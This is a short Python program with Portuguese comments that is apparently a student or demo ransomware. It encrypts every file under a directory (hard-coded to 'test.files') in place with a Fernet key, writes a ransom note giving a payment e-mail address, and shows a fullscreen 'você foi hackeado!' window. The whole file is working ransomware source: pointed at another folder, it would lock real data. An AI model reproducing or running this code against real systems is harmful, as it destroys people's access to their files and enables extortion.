from cryptography.fernet import Fernet
import os
import tkinter as tk

#1 gerar uma chave de criptografia

def geraChave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2 carregar a chave de criptografia

def carregaChave():
    return open("chave.key", "rb").read()

#3 criptografar os arquivos
def criptografaArquivos(arquivos, chave):
    f = Fernet(chave)
    with open(arquivos, "rb") as file:
        dados = file.read()
    dadosCriptografados = f.encrypt(dados)
    with open(arquivos, "wb") as file:
        file.write(dadosCriptografados)

#4 encontrar arquivos para criptografar
def encontraArquivos(diretorio):
    lista=[]
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#5 mensagem de resgate
def mensagemResgate():
    with open("LEIAISSO.txt", "w") as file:
        file.write("Seus arquivos foram criptografados! Para descriptografá-los,\n você precisa pagar o resgate.\n Entre em contato com o e-mail: resgate@ransomware.com")

#6 executar o ransomware
def main():
    geraChave()
    chave = carregaChave()
    arquivos = encontraArquivos("test.files")
    for arquivo in arquivos:
        criptografaArquivos(arquivo, chave)
    mensagemResgate()
    print("Todos os arquivos foram criptografados com sucesso!")

if __name__ == "__main__":
    main()

def mostrarJanela():
    janela = tk.Tk()

    janela.title("teste")
    janela.geometry("1920x1080")
    janela.resizable(False, False)

    #fundo da janela
    janela.configure(bg="black")

    # carregar e centralizar a imagem sobre o fundo preto
    imagen = tk.PhotoImage(file="imagenHack.png")
    fundo = tk.Label(janela, image=imagen, bg="black")
    fundo.place(relx=0.5, rely=0.5, anchor="center")

    titulo = tk.Label(
        janela,
        text="você foi hackeado!",
        font=("Arial", 25),
        bg="black",
        fg="white"
        
    )
    titulo.pack(pady=30)

    mensagem = tk.Label(
        janela,
        text="você foi hackeado!",
        font=("Arial", 11),
        bg="black",
        fg="white"
    )
    mensagem.pack(pady=10)

    janela.mainloop()

mostrarJanela()